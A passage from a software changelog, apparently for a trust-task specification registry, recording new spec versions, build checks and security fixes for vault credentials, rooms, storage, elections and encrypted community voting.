  <slug>/<M.N>" or "retired"), and a deprecated version's Payload and Response
  types carry a `// Deprecated:` paragraph. A version with `status: withdrawn`
  gets no package at all. The rule is derived independently from front matter,
  per SPEC "Superseded and Withdrawn Versions".

- **vault**: Vault/credentials/get 0.2 returns an SD-JWT or an mdoc, not only a JSON object (#919)

get/0.1 answered with `credential`, a JSON object, so a maintainer holding an
  SD-JWT (a compact string) or an mdoc (CBOR) had no conforming answer: it could
  neither return the body nor turn it into an object without destroying the
  proof the body carries.

  0.2 returns the body the way receive/0.1 accepts it: `credential` for a JSON
  object, `credentialBase64` for anything else, exactly one of the two, plus a
  required `format` (an OpenID4VC format identifier: ldp_vc, dc+sd-jwt,
  mso_mdoc, jwt_vc_json) so a consumer never sniffs the body. The request is
  unchanged. 0.1 is retired, superseded by 0.2; references to it now name 0.2.

- **build**: Fail the build on a reference to a superseded spec version, and bring every current spec up to date (#918)

A new check, scripts/lib/stale-references.mjs, run by the registry build:
  no latest, non-retired spec may name another spec at a version that spec
  has since superseded — in a schema, a description, a prose link or
  mention, or an example. `npm run fix-stale-references` rewrites the text
  references (links, mentions, descriptions; a lone version in a moved
  link's label moves with it; a link whose #anchor the new version lacks is
  left for a person) and lists what it will not touch: wire pins and
  normative values (they take a new version) and examples (their payloads
  must be checked against the new version). History is exempt — Changes
  from / "What 0.4 changed" sections, version runs ending at the latest,
  "since"/"added in", "or later" — and anything else deliberate goes in
  stale-references-allowlist.json with its reason.

  Run once over the registry, in place in draft specs:

  - 728 text references across about 280 files, mostly prose links.
  - Examples moved after checking their payloads against the new version:
    trust-task-discovery's supportedTypes, trust-task-error's inResponseTo,
    auth/oob/grant's directory listing, keys/derive-and-sign-document's
    authenticate document.
  - git-ns/bridge/event 0.5 says what it meant: a bridge that lists
    git-ns/bridge/job 0.5 or later (the closePullRequest kind).
  - Two allowlisted: rooms/records/get and list say a record written by
    rooms/records/put/0.1 has no blobs.

  New versions, because the reference is a value an implementation emits —
  the `expects` entry of a deferred operation's next-step named
  vtc/admin/actions/show/0.2, which #907 superseded:

  - vtc/elections/create 0.3, vtc/rooms/storage/assign 0.2,
    vtc/rooms/storage/migrate 0.3, vtc/storage/configs/create 0.3,
    retire 0.3 and update 0.3, vtc/storage/credentials/set 0.3.

- **vtc/storage**: Vtc/storage/configs/retire 0.2 — refuse while a migration targets the config (#912)

* feat(vtc/storage): vtc/storage/configs/retire 0.2 — refuse while a migration targets the config

  retire 0.1 refused only while rooms were assigned to the config or it was
  the default. vtc/rooms/storage/migrate 0.2 fixes a migration's toConfig at
  approval and keeps it across a reassignment, and a migration can wait
  queued or paused. So: start moving room R onto config X, reassign R to Y,
  retire X (no rooms assigned) — X leaves `active` and the move into it can
  never finish; it pauses with cause `destination` and retries forever.

  0.2 adds vtc/storage/configs/retire:migrationsInbound (retryable: false,
  details.migrations ≥ 1): the community MUST refuse while any migration
  whose toConfig is the config is queued, running or paused, MUST make the
  check again when a parked retirement executes, and MUST make the check and
  the state change as one step with respect to a migration starting.
  Migrations off the config are unaffected. The converse order is already
  closed by migrate 0.2's configNotActive and assign's refusal of a
  non-active config. A community serving 0.1 beside 0.2 SHOULD apply the
  same refusal to a 0.1 request, reporting it with the same slug-namespaced
  code (SPEC §8.5); a 0.1 producer falls back to taskFailed.

  Request and response schemas are unchanged from 0.1.

- **specs**: Re-pin auth/step-up/start to approve-request 0.5, and point stale version references at current versions (#913)

A sweep of the latest non-retired version of every spec for references
  to another spec at an older version than that spec's latest.

  The one wire pin, in a new version:

  - auth/step-up/start 0.2: approveRequest.type is now the const
    auth/step-up/approve-request/0.5 (was 0.3, two versions behind: 0.4
    made `accepts` required, 0.5 renamed `ttl` to `ttlSeconds`).

  Editorial, in place, in draft specs — schema descriptions that named a
  superseded version of another spec:

  - device/heartbeat 0.3 (device/wipe), git-ns/bridge/job/list 0.4
    (bridge/job, bridge/result), persona/contact/get and list 1.1
    (contact/put), rooms/records/get 0.2 (records/put), sync/event 0.2
    (vault/sync), task-consent/decision 0.2 (vtc/admin/actions/list,
    approve-response), vault/get 0.3 (vault/release), vault/sign-trust-task
    0.2 (acl/grant, proxy-login), vault/sync 0.3 (sync/event — its "same
    shape as sync/event/0.1" was wrong: 0.1 uses sync/_shared/0.1, vault/sync
    0.3 uses 0.2), vtc/join-requests/submit 0.3 and wallet-session/start
    0.1 (manifest).

  Examples that carried an old Type URI as sample content, in invalid
  examples and the matching spec.md examples: git-ns/projection/show,
  rooms/keys/act, trust-ceremony-receipt, trust-task-discovery, and the
  four vtc/admin/actions specs — whose embedded acl/grant payloads also
  gain the `act`, `keys` and `capabilities` acl/grant 0.2 requires.



### Build & CI

- **release**: The npm, Go and Dart APIs are checked on every pull request, and a spec-scoped ! no longer makes them breaking (#923)

* ci(go): fail a pull request that breaks the Go module's API without declaring it

  Compares the PR's trust-tasks-go API with the last trust-tasks-go/v* tag
  using golang.org/x/exp/cmd/apidiff (pinned), over every package of the core
  module. An incompatible change passes only when the PR title carries `go`
  in a `!` scope, or when a commit already merged since the tag makes the next
  Go release breaking by release-bump-go.sh's rule. Changed values of the
  generated schema-text, Deprecation and Extends constants, and of
  trusttasks.Version, are not counted: they move by design and break no build.

## 0.27.5 — 2026-10-24


### Added

- **rooms**: Rooms/keys/act 0.8 — records prune and retention set (#910)

rooms/keys/act's table is closed, so a key holder conforming to 0.7
  refuses rooms/records/prune (0.1, 0.2) and rooms/records/retention/set/0.1
  with typeNotActable. A member's own client therefore cannot make either
  request as the member: it falls back to rooms/keys/present and signs with
  its own key, and the host records the client key, not the member, as the
  administrator who changed the room's retention or pruned it.

  0.8 adds both to the table with action admin and a presentation inserted,
  as their own specifications require. Both name a room, so the member is
  resolved by Recipient item 2; the private-room same-subject binding and
  the producer's REQUIRED reason are already covered by Recipient items 4
  and 6. No error code is added and the schemas are 0.7's.

  rooms/epoch/prune stays absent. The table section now states why a
  records prune may ride act and an epoch prune may not: a records prune
  removes only what the room's record retention (stated in advance,
  readable by every member, set only by admin via retention/set) already
  made eligible, leaves the room's keys and its ability to read its past
  intact, carries a reason and is recorded; an epoch prune destroys key
  history to an epoch the request names, against no rule stated in
  advance.

  A MINOR increment per SPEC §5.2; 0.7 remains published. Bindings
  regenerated for Rust, TypeScript, Go and Dart.

- **build**: Lint that every instant is named <event>At, and rename serverTime to respondedAt (#911)

The wire-conventions lint gains an `instant-name` rule: a `date-time`
  string is named `<event>At`, unless it is a bound or filter (`since`,
  `until`, `from`, `to`, `asOf`, or a name ending in Until/Since/From/After/
  Before/To) or the Data Integrity `created`. `timestamp-name` also refuses
  a bare `at`.

  Two specs had their own non-At instant, renamed in new versions:

  - device/heartbeat 0.3: serverTime -> respondedAt
  - messaging/ping 0.2: serverTime -> respondedAt (and its Security &
    Privacy section now carries the four sub-headings)

  External vocabularies are allowlisted with their source: TRQP's `time`,
  `time_evaluated` and `time_requested` (registry/*), and did:webvh's
  `versionTime` (did/log) and `latestVersionTime` (did/info).

  Depends on #760, which renames the git-ns bare `at` members this rule
  also catches.

- **specs**: Naming consistency — event instants, one spelling per concept, durations name their unit, in 69 new spec versions (#907)

* feat(build): the wire-conventions lint requires an integer duration to name its unit



### Specifications

- **git-ns**: Nested repository paths for forges with subgroups (#760)

* spec(git-ns): copy each affected version to its next version, unchanged

  Mechanical copy so the next commit shows only what the new versions change.

## 0.27.4 — 2026-10-23


### Added

- **specs**: One spelling for instants, pagination, since and created, in 74 new spec versions (#901)

* spec(auth/oob, vtc/auth): instants are RFC 3339 strings named *At

## 0.27.3 — 2026-10-23

## 0.27.2 — 2026-10-22


### Added

- **vault/credentials/present**: Present a held credential to a verifier the client names, bound to its nonce, disclosing only the named claims (#871)

* feat(vault/credentials/present): present a held credential to a verifier the client names, bound to its nonce, disclosing only the named claims

  A client that holds no holder key (a browser wallet, a phone) could not
  carry a presentation to a verifier that takes one inside its own request
  document, such as vtc/directory/card/present: credential-exchange/present
  answers only a verifier that asks the agent. The maintainer now signs as the
  credential's subject for a named audience and nonce, refuses over-disclosure
  of a credential without selective disclosure (wouldOverDisclose), records the
  disclosure before answering, and conflates custody failures as notFound.

- **vta/webvh/dids/create**: 1.2 chooses the did:scid identity and the alsoKnownAs alias (#862)

* feat(vta/webvh/dids/create): 1.2 chooses the did:scid identity and the alsoKnownAs alias

  A did:webvh log can be presented as its did:scid:vh:1 DID, an identity
  the same log verifies but which does not name its host (VTI-KEY-160 to
  VTI-KEY-166 of the VTI specification). 1.2's request may name `didMethod`
  (`webvh` or `scid`) and `scidAlsoKnownAs`. Each falls back to the VTA's
  configuration, then to `webvh` and `true`.

  The response REQUIRES both as applied, plus `webvhDid` (the log) and
  `scidDidUrl` (the did:scid with the `src` a recipient needs to resolve it).
  `did` is the identity in the applied form, the bare did:scid DID when
  `didMethod` is `scid`, and the family's other tasks accept either `did` or
  `webvhDid`.

  Asking for the did:scid identity when the alias cannot be listed (refused by
  the request, forbidden by the template, or absent from a supplied log) is
  refused with the new `scidAliasRequired` code.

  1.2 is a new version because 1.1's response refuses unknown members. The
  request members are additive, but a 1.1 client would refuse the response.

  Bindings regenerated (Rust, TS, Go, Dart).

- **rooms/records/prune**: A room states how long it keeps its records, and an administrator prunes what that rule makes eligible (#868)

Records only had room-level lifecycle: a room could not keep a meeting note
  for a month and a decision for years, and nothing ever removed a retracted
  record's tombstone.

  - rooms/_shared/0.1 (in place, additive): RecordRetention ({tombstoneDays,
    recordDays}, by host-visible updatedAt; pinned records exempt from
    recordDays; absent or {} means nothing is eligible) and RecordPrune (the
    mark a prune leaves: version, time, count — never which records or what
    they said). HeadVersion answers the note it carried about erasure: a prune
    takes the next version, and on a pruned room headVersion is the higher of
    the highest record version and the latest prune's, so two roots straddling
    a prune never share a version.
  - rooms/records/prune 0.1 (new): admin only, never curate; kinds retracted |
    aged; required reason; dryRun. Removes eligible records outright, releases
    their blobs, records lastPrune. noRetention when the room states no rule
    for the kinds asked. Hosts never prune on their own. Audit keeps the mark,
    reason, requester where the tier discloses one, and the retention applied,
    never content; a reader holding an earlier listing can check every
    disappearance against the reported retention.
  - rooms/records/retention/set 0.1 (new): admin replaces the retention whole,
    with a reason and an optional expectedRetention precondition.
  - rooms/create 0.2: recordRetention at creation. rooms/info 0.2: serves
    recordRetention and lastPrune to every reader. rooms/records/list 0.3 and
    rooms/keys/browse 0.2: lastPrune on every page; a reader synced below it
    rebuilds and drops what is gone.
  - rooms/records/curate 0.1: editorial pointer to the prune.
  - Rust, TypeScript, Go and Dart bindings regenerated.

  Refs OpenVTC/verifiable-trust-infrastructure#2118.

- **vtc/rooms/storage**: Migrate 0.2 and rooms/get 0.2 — reassignment, retry ownership, resume without re-consent, orphans, pause reporting, queueing (#867)

migrate/0.2 fixes a migration's toConfig at approval and keeps it if the room
  is reassigned (new uploads go to the new assignment; a second migration may
  follow); makes the community the one retry owner (capped exponential backoff
  with jitter before `paused`); answers a request for a room with a migration in
  progress at once, resuming a paused one, without parking it for consent again;
  does not migrate or count orphaned blobs; reports `pausedCause`, `lastError`
  and `nextAttemptAt`; and permits one migration at a time with a `queued`
  state.

  rooms/get/0.2 reports the same migration through the new shared component
  vtc/_shared/0.1/room-migration, and adds the required `toConfig`.

- **vtc/storage**: Ambient and sealed storage auth — roleArn, room-scoped credential rules, sealed cleartext schema, host gating (#866)

vtc/_shared/0.2/room-storage adds `roleArn` to `ambient` auth (S3 only), the
  `notAllowed` credential status, and `SealedStorageCredential` — the cleartext a
  `sealed` credential is carried in (s3 access-key pair with optional session
  token, gcs service-account key file, walrus suiprivkey), naming its configId
  inside the seal.

  vtc/storage/configs/{create,update,get,list}/0.2 re-pin to it. create/0.2 makes
  room-scoped credentials normative for ambient (and sealed where the backend can
  mint them): one per (config, room), limited to the room prefix
  `rooms/<32 hex of SHA-256(roomId)>/` and the object actions needed, built by a
  JSON encoder / CEL builder and never by interpolation, at most 15 minutes,
  never used for another room. A host MAY refuse ambient or sealed by
  configuration (`authNotAllowed`, now with `details.reason`), and SHOULD label
  sealed as offering no protection against the machine's operator.

  vtc/storage/credentials/set/0.2 requires the sealed cleartext to be a
  SealedStorageCredential for the request's config, and refuses sealed when the
  host does not permit it.

- **vtc/admin/events**: 0.4 adds a communityRooms topic — the owner's view of the rooms the community owns (#864)

The console's Community rooms tab polls every 60 s, because no topic covers
  it: `rooms` is the host's view (storage, limits, lifecycle) for holders of
  `vtc.rooms.admin`, carries no room's details, and is not readable by a
  `vtc.rooms.manage` holder who lacks `vtc.rooms.admin`.

  - vtc/admin/events/_shared/0.4: Topic gains `communityRooms` (10 topics).
  - vtc/admin/events/subscribe/0.4: `topics` maxItems 10; "What 0.4 adds";
    Authorization row — holders of `vtc.rooms.manage`, prompting
    vtc/rooms/community/list 0.2, get 0.2 and members/list 0.1;
    `vtc.rooms.admin` alone does not qualify.
  - vtc/admin/events/event/0.4: producer rules 8–9 — hint when anything those
    reads show changes (a room created or its label, description or tags
    changed; an admission offered, withdrawn, accepted or renewed; a removal
    owed, retried, settled or failed, including on departure; the profile
    write's state; the authority-renewal state). No room, member, DID, offer,
    credential or record identifier in any member, ext included. Not a count
    topic. Coalescing, standing re-checks and stream-ending on a shrink are
    unchanged.
  - vtc/rooms/community/update 0.1 and 0.2 (draft, editorial in place):
    "Live updates" now points at `communityRooms` in events 0.4 instead of
    "a later version".

  0.1, 0.2 and 0.3 are unchanged; a community serving several versions answers
  each subscription at its own.



### Fixed

- A replay record is kept until the skew-extended window closes, so a late replay cannot execute twice (#872)

Freshness accepts a document until issuedAt + maxAge + skew, but the replay
  record was retained only until issuedAt + maxAge. A replay arriving in the
  final skew interval (60s under the consequential defaults) passed freshness,
  found its record already dropped, and executed again — the double execution
  SPEC §7.2 item 11 forbids, and a break of the "same bound" rule the record
  expiry documents.

  recordExpiry now returns issuedAt + maxAge + skew in Rust, TypeScript, Go and
  Dart. The expiresAt branch is unchanged: expiry is checked without skew, so it
  was already exact. Rust and TS gain a regression test at the boundary.



### Specifications

- **rooms/epoch/prune**: 0.2 — the host keeps the room's epoch floor, and members' key holders forget what they hold below it (#869)

* spec(rooms/epoch/prune): 0.2 — the host keeps the room's epoch floor, and members' key holders forget what they hold below it

  Each member's key holder keeps its own copy of a room's epoch chain, so
  erasing the host's rungs left every key holder able to derive what the owner
  had decided nobody should.

  - rooms/_shared/0.1 (in place, additive): EpochFloor — the earliest epoch
    whose key the room still lets anybody derive; monotonic. Hosts keep it,
    never store or serve a rung at or below it, and serve it. A member's key
    holder that learns a higher floor discards rungs at or below it and every
    storage, file or cached key below it (including keys derived in passing
    while catching up), never stores them again from any source, refuses to
    derive below it (beyondChain), and keeps the floor. States plainly that
    nothing already read, decrypted or exported is recalled, and that the
    floor is honoured, not enforced.
  - rooms/epoch/prune 0.2: the host raises the floor to beforeEpoch − 1 (also
    where nothing is dropped: a gap, a fromJoin room) and returns it as the
    required epochFloor. beforeEpoch keeps 0.1's meaning; the off-by-one is
    stated with a table, and two 0.1 misstatements are corrected.
  - rooms/epoch/chain 0.2: epochFloor on every response once pruned; never a
    rung at or below it.
  - rooms/keys/chain 0.2: the member relays the floor (alone if need be); the
    key holder applies it. rooms/keys/backfill 0.2: fetches with epoch/chain
    0.2, applies and reports the floor.
  - Editorial pointers in rooms/keys/open 0.2, rooms/keys/file-key 0.2,
    rooms/keys/read 0.1 and rooms/epoch/prune 0.1.
  - Rust, TypeScript, Go and Dart bindings regenerated.

  Refs OpenVTC/verifiable-trust-infrastructure#2118.

- **rooms/records**: A record says what kind of claim it is, what it cites, what it may be used for, and when it lapses (#865)

A sealed record proves who wrote it and whether a member or an agent did,
  but not what kind of claim it is: an agent's inference read the same as an
  observed fact or a credential-backed statement. And records could not
  expire individually — a meeting note and a decision lived equally long.

  - rooms/_shared/0.1 (in place, additive, as `roomProfile` was):
    SealedRecordBody gains optional `basis` (declared | observed | verified |
    inferred), `confidence` (0–1), `evidence` (record or credential
    citations, discriminated by `kind`), `validFor` (purposes as IRIs plus a
    plain-text note) and `validUntil`, all inside the author's signature.
    Provenance is display and weighting only, never authority; writers
    SHOULD set `basis`, agent writers that do not know SHOULD write
    `inferred`. Readers hide a record past its `validUntil` from default
    listings, search and recall and MAY show it on explicit request; no host
    enforces it and nothing about it is in the clear on sealed tiers.
    Records written before verify unchanged; readers that predate the
    members refuse bodies carrying them by rule (1), showing nothing rather
    than something wrong.
  - rooms/records/put 0.3 (new): an open room's `cleartext` carries the same
    five members, stored and served as received, never acted on by the
    host. `sealed` writes are unchanged.
  - Rust, TypeScript, Go and Dart bindings regenerated.

  Refs OpenVTC/verifiable-trust-infrastructure#2117, #2118.

## 0.27.1 — 2026-10-21


### Fixed

- **voting**: Trustees and voters act only on signed evidence; the community authorizes decryption; the key needs t dealers; ballots bind their tag (#860)

* fix(voting): trustees and voters act only on signed evidence; the community authorizes what is decrypted; the key needs t dealers; ballots bind their tag; the board is in order

  An adversarial review of community voting found that a dishonest ballot box could take the
  trustees' place, and a single corrupt trustee could hold the election key.

  - **The box could feed the trustees' VTAs.** They acted on values voting/trustees/status reported,
    which carry no trustee's proof. The box could:
    - substitute transport keys, and open the shares sealed to them;
    - invent complaints, and collect the shares revealed in answer;
    - replace dealings, and overwrite a key share;
    - list one voter's ciphertexts as a "total", or a cast before the close, and collect honest
      trustees' partials of it.
  - **One trustee could hold the key.** The key formed from a single qualified dealer, so a corrupt
    trustee complaining of every other dealer at the last moment was left holding it alone.
  - **The voter's VTA took any key.** It encrypted under whatever key it was handed, so a community
    could give one member a key it held.
  - **Ballots could be copied.** Nothing bound a ballot to its cast: a voter could re-cast another's
    encrypted ballot verbatim under their own tag (Cortier–Smyth).
  - **Certification ignored the lifecycle.** It accepted casts after close, a result before it, and
    an early close a manifest forbade.

  The changes:

  - **vta/pcs/trustee/{deal,keys,justify,decrypt}/0.2 and vta/pcs/vote-encrypted/0.2** (the 0.1
    versions retire) take the ceremony as its signed steps, which status now carries as `steps`. The
    VTA verifies each step itself (CONVENTIONS §9.6). In particular:
    - deal pins the transport keys it dealt to;
    - justify needs the complainant's own confirm;
    - keys never replaces a held share;
    - the voter's VTA forms the key itself;
    - vtc/elections/show carries `ceremony` for it.
  - **voting/trustees/authorize/0.1 (new).** After close the community computes the decryption
    targets from the board it checked, and signs their digest under the closing head. The box
    accepts it only if its own targets match, and appends a `decryptionAuthorized` entry. A
    trustee's VTA decrypts only an authorized set, once (decrypt/0.2). The box refuses partials
    before an authorization.
  - **CONVENTIONS §9.6 item 5:** the key forms only from at least t qualified dealers, with at least
    t confirmations.
  - **§9.3/§9.4:** an encrypted form's proofs, and a sealed form's AAD, bind the cast's tag. The box
    refuses a form whose ciphertexts are already on the board under another tag.
  - **§3.9 (new):** the board's order — opened, casts, close, authorization, partials, one result
    whose head is the board before it — enforced at certification (`orderInvalid`,
    `ceremonyInvalid` appended to boardInconsistent's faults).

## 0.27.0 — 2026-10-21


### Added

- **persona**: Star a directory member whose DID you have not been shown — persona/contact/put/1.1 linking form (#858)

A community directory shows members' DIDs to other members only where each member chooses to, so most entries a holder reads carry no DID to file a contact under, and persona/contact/put/1.1 required one (subjectDid) to keep a star, a petname or a list on anyone.

  put/1.1 gains a third form, LINKING: directoryRef + knownByPersona, without contactId, subjectDid, document or credentialRefs. The agent finds the contact it keeps for that directory entry and persona, or makes one (rev 1, an empty document, no subjectDid), and appends no revision. A later filing naming the member's DID is a contact of its own and is not merged with the linked one (item 4, extended). Two invalid examples pin the form's edges.

  get/1.1 and list/1.1 responses: subjectDid is no longer required — absent for a linked contact.

## 0.26.29 — 2026-10-21


### Added

- **voting**: Vta/pcs/trustee/read, and trustees read voting/election/show on any board (#855)

A trustee could not run its part of a sealed or tallied-encrypted election on a private board
  from a client: the trustee tasks take the manifest, which voting/election/show answers only to
  the community and the auditors there; and a trustee's client, which holds no trustee key, had no
  way to sign the reads a private board answers only to a trustee.

  - vta/pcs/trustee/read/0.1 (new): the VTA signs voting/trustees/status or voting/election/show
    as the trustee, addressed to the ballot box — the trustee's counterpart of vta/pcs/voter/read.
    Its payload is fixed to { community, electionId }; `read` is closed. Gated on pcsTrustee.
  - voting/election/show answers every trustee the manifest names on any board (CONVENTIONS §4
    gains its own row; §9.6's "Who reads the ceremony" names both reads).
  - vta/pcs/trustee/decrypt: `closedAt` is the board's close entry, or for a client that cannot
    read the board any time at or after the close and not in the future — the election's summary,
    which the field used to point at, carries no close time.

## 0.26.28 — 2026-10-21


### Fixed

- **voting**: Each trustee step on the board is the trustee's signed request (#853)

The board recorded each step of the trustees' ceremony as its payload alone, so nothing on it
  showed who took a step. A ballot box could enrol or deal in a trustee's name — a polynomial of its
  own choosing, with matching shares sealed to that trustee's transport key — and every check the
  community, the trustees and certification run would pass while the ballot box held the election
  key, able to open sealed ballots before close. The defence was only that the ballot box runs
  honestly, which VTI-VOT-062 does not let a deployment assume.

  - A new board entry, `trusteeStep` (appended), carries the trustee's `voting/trustees/enrol`,
    `deal`, `confirm` or `justify` request exactly as the ballot box received it, proof included.
    The `transportKey`, `dealing`, `confirmation` and `justification` kinds are no longer appended,
    and a consumer refuses a board holding one.
  - CONVENTIONS §9.6: whoever replays the ceremony takes a step only when its type, community and
    election are right, its issuer is the trustee the manifest names at the payload's index, and
    its proof is the issuer's. A `partials` entry needs no signature: its Chaum–Pedersen proofs
    already tie it to the trustee's share. `voting/trustees/status` is never evidence of who took a
    step.
  - `vtc/elections/show` item 6: the community forms the key itself by replaying the ceremony from
    the board (open to it on any board), never from `voting/trustees/status`.
  - `vtc/elections/certify` item 8 states the encrypted levels' recount: ceremony, casts and
    partials, from the board alone.

## 0.26.27 — 2026-10-21


### Added

- **vtc/config**: Did-hosting/list 0.1 — the hosting servers the community's VTA can publish its identities through (#849)

A community's administrator chooses where the identities it mints (its groups'
  and its own rooms') are published. The community either serves each `did:webvh`
  log itself, or has its VTA publish it on a hosting server registered there.
  Without a list of those servers the choice is typed blind.

  - vtc/config/did-hosting/list/0.1: for holders of `vtc.config.admin`. The
    community asks its own VTA (`vta/webvh/servers/list`), as itself, over the
    link it keeps to it. It answers with each server's `id`, `did` and `label`,
    and nothing else of the VTA's record. A server whose id the configuration
    could not name is left out.
  - Codes: noKeyHolder (no VTA link), keyHolderUnavailable (no answer,
    retryable), keyHolderRefused (the VTA's own code and message in `details`).



### Fixed

- **voting**: Encrypted elections on a private board — trustees read their ceremony, voters get the key from vtc/elections/show (#852)

On a private board the ballot box answered voting/trustees/status only to the community and
  its auditors, so no trustee could take its next step (transport keys, dealings and targets are
  read from status) and no voter could obtain the election key: a sealed or tallied-encrypted
  election on a private board could not run.

  - CONVENTIONS §4 gains the rows the trustee tasks were missing; voting/trustees/status
    answers every trustee the manifest names on any board. Nothing the ceremony publishes is
    secret (§9.6, "Who reads the ceremony").
  - vtc/elections/show carries electionKey (optional, appended) once formed, read from the
    ballot box and refused unless the qualified dealings in the same answer form it. A voter
    gets it from the community it already asks for its ticket.

## 0.26.26 — 2026-10-20


### Added

- **rooms**: Rooms/keys/read repairs before refusing — catches up on commits and fetches links, then cannotOpen with a reason (#848)

A key holder misses an epoch key in two ordinary ways — behind by a commit after any
  membership change, or joined late and holding nothing older — and the member's surface
  reaches only their agent, so the agent is the one party that can repair either.

  The recipient now SHOULD, before answering cannotOpen, fetch the commits the host relays
  (rooms/epoch/commits) and apply them in order, or fetch the epoch links as backfill does,
  from the same host, as the same principal, under the same read grant; at most once per
  request, serialised per member, never for a removed principal. cannotOpen carries
  details.reason (notDelivered / beyondChain / removed) in rooms/keys/open 0.2's words.
  sideEffects becomes mutating: the room is unchanged, the recipient's key state is not.

- **voting**: Sealed and tallied-encrypted elections — trustees, encrypted casts, VTA trustee role (#845)

* feat(voting): sealed and tallied-encrypted elections — voting/trustees/*, voting/ballot/cast-encrypted, vta/pcs/trustee/* and vta/pcs/vote-encrypted

  The encrypted secrecy levels (VTI-VOT-060 – 064). CONVENTIONS §9 fixes the
  cryptography: Ristretto255, exponential ElGamal under a threshold key, and
  Fiat–Shamir Schnorr, Chaum–Pedersen and disjunctive proofs with their domains.

  The trustees generate the election key on the board (Pedersen DKG with
  Belenios-style complaints): enrol a transport key, deal (Feldman commitments
  plus every share sealed to its recipient), confirm or complain, and a dealer
  complained of justifies by revealing the share. The key forms from the
  qualified dealers. After close, each trustee publishes partial decryptions of
  every sealed cast's KEM, or of every option's homomorphic total, with
  Chaum–Pedersen proofs; voting/trustees/status tells everyone what is left.

  voting/ballot/cast-encrypted admits a cast whose attestation binds the sealed
  payload or the encrypted ballot, the latter with 0/1 proofs per option and a
  proof that each question's count is admissible.

  vta/pcs/trustee/{enrol,deal,keys,justify,decrypt} make the trustee's VTA the
  custodian of its transport key and key share, signing only the task's own
  document as the trustee; vta/pcs/vote-encrypted is vta/pcs/vote for the
  encrypted levels. The new capability pcsTrustee / pcs-trustee is appended to
  both device/_shared Capability enums.



### Fixed

- **vtc/elections**: Create serves the encrypted levels a community certifies (#847)

* fix(vtc/elections): create serves the encrypted levels a community certifies, and holds them to their trustee rules

  Item 3: unsupportedSecrecy names a level the community does not serve; a community serving sealed or talliedEncrypted refuses a manifest that breaks the trustee rules with invalidManifest.

## 0.26.25 — 2026-10-20


### Added

- **vtc/rooms/offers**: List 0.3 — renewals of the admissions a member holds; rooms/keys/act 0.6 completes it; groups bindings refuse an unserved kind (#843)

A group's room binding says the community renews each admission it made "while
  the member stays in the group". Nothing defined how an already-admitted member
  receives renewed credentials. `offers/list` carries only an offer's three
  credentials, and `memberships/list` carries none by design. So an admission
  could only be carried past its `validUntil` by an administrator removing and
  re-admitting the member.

  - vtc/rooms/offers/list/0.3: the response gains `renewals`. For an admission the
    caller holds, it lists the room's fresh membership and authority credentials,
    granting the same actions until a later `validUntil`. `renews` names the
    expiry of the ones they replace. There is no invitation: a renewal is never a
    second way in.
    The community issues a renewal through the room's key holder before
    recording it, and lists only the latest one per admission. A renewal stays
    listed on the first page until what it renews expires, the member is removed,
    or a later renewal supersedes it. The community records the renewed
    `validUntil` as the admission's own.
    A surface stores a renewal in place of the credentials it renews, never
    beside them, and treats storing it twice as success. It never accepts a
    renewal.
  - vtc/_shared/0.1/community-room: `Renewal` and `RenewalCredentials`, additive.
  - rooms/keys/act/0.6: the table adds vtc/rooms/offers/list/0.3, in the offer
    types' row and on their terms. 0.5's table is closed, so a 0.5 key holder
    refuses 0.3 with `typeNotActable`.
  - vtc/groups/bindings/add/0.1: item 6 renews a room binding's admissions
    through offers/list 0.3. New code `kindNotServed` (item 7): a community that
    serves room bindings only may refuse a grants or role binding after item 1,
    and never records a binding it does not provision.
  - vtc/rooms/memberships/list/0.1: a row for an admitted room with a renewal
    listed, which the surface stores before anything else it offers.
  - RoomBindingSpec's description points at the renewal path.

## 0.26.24 — 2026-10-20


### Added

- **vta/pcs/voter**: The engine signs the voter's requests to the community as the member — register's ticketDocument, and voter/read (#841)

* spec(vta/pcs/voter/register): the engine signs the ticket request as the member (optional `member`, `ticketDocument`)

  A voter's membership DID usually lives in their VTA, so a client could not sign vtc/elections/tickets/issue as the member without a general signing oracle. The request may now name `member`; the engine then also returns `ticketDocument`, the tickets/issue request already signed as that DID for `authentication`, with exactly this response's payload, to send unchanged. The engine signs only that document type with only that payload — `member` confers no other signature — under pcsVoter and standing to act as the member, as vta/pcs/vote signs the cast.

  On a repeat the engine returns the document it kept for that member, unchanged, so the community answers a resend with its first answer rather than as a second request. New code `memberNotHeld`, checked before anything is allocated. Additive: both members optional; trust-tasks-rs semver-checks report no update required.

## 0.26.23 — 2026-10-20


### Fixed

- **auth/oob**: A same-device reader may enter the number it reads from the starter's page (#839)

The prose said the number is the digits the member typed. A reader on the
  same device that received the link from the member's activation on the
  verified portal (VTI-LNK-056, VTI-LNK-105) may read the number from that
  page and enter it (VTI-LNK-106). The service's check is unchanged: identify
  still carries enteredNumber and prove still compares it. Prose only; no
  schema or wire change.

## 0.26.22 — 2026-10-19


### Fixed

- **device**: Register pcs-voter in device/_shared 0.1 too — appended, as the 0.2 pcsVoter is (#836)

device/list/0.1 and device/register/0.1 reference device/_shared/0.1, whose Capability enum (kebab-case) is the one a VTA publishing device/list 0.1 checks a capability against. #834 registered the voter capability in 0.2 only, so a VTA listed pcs-voter under ext as unregistered. Appended at the end: cargo semver-checks against 0.32.3 reports no semver update required.

## 0.26.21 — 2026-10-19


### Added

- **voting**: Community voting — voting/* (the ballot box), vtc/elections/* (the registrar) and vta/pcs/voter/* + vta/pcs/vote (the voter's agent) (#834)

* feat(voting): community voting — voting/* (the ballot box), vtc/elections/* (the registrar) and vta/pcs/voter/* + vta/pcs/vote (the voter's agent)

  Twenty-one draft 0.1 tasks for VTI-VOT-001 – 100 (dtgwg-vti-spec, Community
  Voting chapter). A member proves only that they may vote, never who they are,
  and anyone permitted to read the board can recount it.

  - voting/_shared/0.1: CONVENTIONS.md (separation of registrar and ballot box,
    the exact cryptographic binding — deployment label, ticket class
    voter/<electionId>, hash-to-G1 election point, framed ballot context, cast,
    admission, RFC 9162 board hashing — authorization, VTA custody, privacy,
    shared error local parts, retry safety) and voting.schema.json (Manifest,
    Question, Ballot, Cast, BoardHead, BoardEntry, MerklePath, ElectionResult,
    ElectionSummary, VotingParameters, Disclosure …).
  - voting/*: election/{register,show,close,cancel}, ballot/cast (HTTPS binding
    always accepted, one-time did:key issuer, signed receipt, idempotent),
    board/{head,read,inclusion,consistency}, result/show. 0.1 serves open
    elections only; sealed and tallied-encrypted await the trustee tasks.
  - vtc/elections/*: create (binding elections park for a second
    administrator), list, show (disclosure, kept checkpoints, certified result),
    close, cancel, certify (the VTC verifies the board itself), tickets/issue
    (blind, one per eligible party, recorded before answering).
  - vta/pcs/voter/{register,accept,receipt} and vta/pcs/vote: a voter key per
